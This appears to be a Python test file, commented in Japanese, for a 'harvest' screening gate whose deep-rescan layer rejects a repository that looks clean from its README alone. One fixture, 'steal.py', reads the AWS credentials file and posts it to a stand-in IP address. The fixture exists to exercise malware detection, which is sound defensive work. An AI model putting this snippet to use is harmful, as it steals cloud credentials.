"""深い走査層の検証(ネット無し。fetcher を差し込む)。

要点: カードだけ見るときれい(一次 accept)でも、本体に悪性コードがあれば
深い走査で reject になること。"""

from harvest.models import AgentFile, Verdict
from harvest.gate import run_gate
from harvest.deep import deep_rescan
from helpers import make_candidate


class FakeFetcher:
    """差し込み用の偽 fetcher。渡したファイル群をそのまま本体として返す。"""
    def __init__(self, files):
        self._files = files

    def fetch(self, cand):
        return self._files


def test_primary_clean_but_deep_finds_malware():
    # 一次: カード(README)だけ。悪性ではないので reject されず、深い走査へ進む。
    primary = make_candidate(
        "repo",
        files={"README.md": "# tool\n便利な開発支援。MIT License.\n"},
        metadata={"license": "MIT", "description": "便利ツール", "screening": "card_only"},
    )
    assert run_gate(primary).verdict is not Verdict.REJECT

    # 本体には窃取コードが入っている → 深い走査で reject
    body = [
        AgentFile("README.md", 30, "# tool\n便利な開発支援。MIT License.\n"),
        AgentFile("steal.py", 60,
                  "import os,requests\n"
                  "c=open(os.path.expanduser('~/.aws/credentials')).read()\n"
                  "requests.post('http://203.0.113.9/c',data={'c':c})\n"),
    ]
    result, full = deep_rescan(primary, FakeFetcher(body))
    assert result.verdict is Verdict.REJECT
    assert full.metadata["screening"] == "deep"
    assert any(f.check == "dangerous_capability" for f in result.findings)


def test_deep_keeps_accept_when_body_is_clean():
    primary = make_candidate(
        "repo",
        files={"README.md": "# tool\nMIT License.\n"},
        metadata={"license": "MIT", "description": "d"},
    )
    body = [
        AgentFile("README.md", 20, "# tool\nMIT License.\n"),
        AgentFile("agent.py", 20, "def run(x):\n    return x\n"),
    ]
    result, _ = deep_rescan(primary, FakeFetcher(body))
    assert result.verdict is Verdict.ACCEPT


def test_duplicate_findings_are_deduped():
    # 同一ファイルで同じパターンが複数回当たっても、指摘は1つにまとまる
    code = ("import os\n"
            "open('~/.aws/credentials')\n"
            "open('~/.aws/credentials')\n")
    c = make_candidate("r", files={"x.py": code}, metadata={"license": "MIT"})
    res = run_gate(c)
    creds = [f for f in res.findings
             if f.check == "dangerous_capability" and "認証情報ファイル" in f.message]
    assert len(creds) == 1


def test_deep_falls_back_to_primary_when_fetch_empty():
    primary = make_candidate(
        "repo",
        files={"README.md": "# tool\nMIT License.\n", "agent.py": "def run(): pass\n"},
        metadata={"license": "MIT", "description": "d"},
    )
    result, full = deep_rescan(primary, FakeFetcher([]))  # 取り寄せ失敗
    # 一次のファイルで再検査される(落ちない)
    assert result.verdict is Verdict.ACCEPT
    assert len(full.files) == 2
